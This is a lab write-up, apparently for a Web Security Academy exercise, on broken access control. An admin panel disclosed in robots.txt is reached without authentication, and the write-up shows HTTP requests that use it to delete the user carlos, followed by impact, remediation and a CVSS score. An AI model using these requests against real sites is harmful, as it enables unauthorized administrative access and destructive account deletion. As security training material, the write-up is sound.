# Title: Broken Access Control via Unprotected Admin Functionality

## Description
The application exposes administrative functionality at a fixed, predictable URL without enforcing any access-control checks. The admin panel relies on "security through obscurity" — it is simply not linked in the UI for normal users — but performs no server-side authorization. The location is even disclosed in `/robots.txt`. Any unauthenticated user who knows or discovers the path can access privileged administrative actions.

## Steps to Exploit
1. Request `/robots.txt` and observe a `Disallow` entry referencing the admin path (e.g., `/administrator-panel`).
2. Browse directly to `/administrator-panel`.
3. Observe that the admin interface loads without authentication or authorization checks.
4. Use the exposed functionality to delete the user `carlos`.

## Proof of Concept

**Disclosure via robots.txt:**
```
GET /robots.txt HTTP/1.1

User-agent: *
Disallow: /administrator-panel
```

**Direct access (no authentication):**
```
GET /administrator-panel HTTP/1.1
Host: LAB-ID.web-security-academy.net
```

**Privileged action:**
```
GET /administrator-panel/delete?username=carlos HTTP/1.1
```

The admin panel renders and the delete action succeeds for an unauthenticated user, confirming missing access control.

![9101](images/9101.png)
![9102](images/9102.png)
![9103](images/9103.png)

## Impact
- Unauthenticated access to administrative functionality.
- Ability to delete users, modify data, and fully control the application.
- Complete breakdown of the authorization model.
- Loss of confidentiality, integrity, and availability.

## Mitigation / Remediation
1. Enforce server-side authorization checks on every administrative endpoint (verify authenticated admin role).
2. Never rely on obscurity (hidden URLs) for access control.
3. Apply deny-by-default access policies and centralize authorization logic.
4. Do not list sensitive paths in `robots.txt`; restrict them via proper authentication.
5. Audit and test access controls regularly.

## CVSS Score
**CVSS v3.1 Score: 9.8 (Critical)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

### CVSS Justification
- **Attack Vector: Network** — Exploitable remotely via HTTP requests.
- **Attack Complexity: Low** — Browsing to a disclosed URL.
- **Privileges Required: None** — No authentication required.
- **User Interaction: None** — Fully attacker-driven.
- **Scope: Unchanged** — Impact within the application.
- **Confidentiality Impact: High** — Full access to admin data/functions.
- **Integrity Impact: High** — Arbitrary admin actions (e.g., user deletion).
- **Availability Impact: High** — Destructive actions can disrupt service.
